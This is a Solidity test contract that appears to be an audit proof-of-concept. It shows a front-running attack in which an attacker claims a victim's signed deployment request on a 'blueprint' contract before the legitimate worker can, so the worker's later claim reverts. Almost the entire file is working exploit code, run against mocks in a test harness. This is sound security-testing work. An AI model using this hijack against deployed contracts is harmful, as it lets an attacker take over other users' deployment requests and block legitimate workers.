// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal legitWorker;
    address internal relayer;
    MockERC721 internal nft;

    uint256 internal constant TOKEN_ID = 1;
    bytes32 internal constant PROJECT_A = bytes32(uint256(0xA));
    bytes32 internal constant PROJECT_B = bytes32(uint256(0xB));
    string internal constant BASE64 = "base64Proposal";
    string internal constant SERVER = "app.crestal.network";

    function _setupNft() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
    }

    function _beforeProbe() private returns (bool okBefore) {
        vm.prank(address(0xAAAA));
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(PROJECT_A, BASE64, SERVER);

        vm.prank(legitWorker);
        okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJECT_A, reqA)
        );
    }

    function _createSignedRequest(uint256 pkVictim) private returns (bytes32 reqB) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_B, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pkVictim, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        reqB = blueprint.createAgentWithSigWithNFT(
            PROJECT_B, BASE64, address(0), SERVER, sig, TOKEN_ID
        );
    }

    function _afterProbe(bytes32 reqB) private returns (bool okAfter) {
        vm.prank(legitWorker);
        okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJECT_B, reqB)
        );
    }

    function exploit() internal override {
        uint256 pkVictim = 0xA11CE;
        victim = vm.addr(pkVictim);
        attacker = vm.addr(0xB0B);
        legitWorker = address(0xC0FFEE);
        relayer = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupNft();

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "legit worker claim before attack failed");

        bytes32 reqB = _createSignedRequest(pkVictim);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(PROJECT_B, reqB);

        bool okAfter = _afterProbe(reqB);
        assertFalse(okAfter, "legit worker claim after attacker hijack should revert");
    }
}
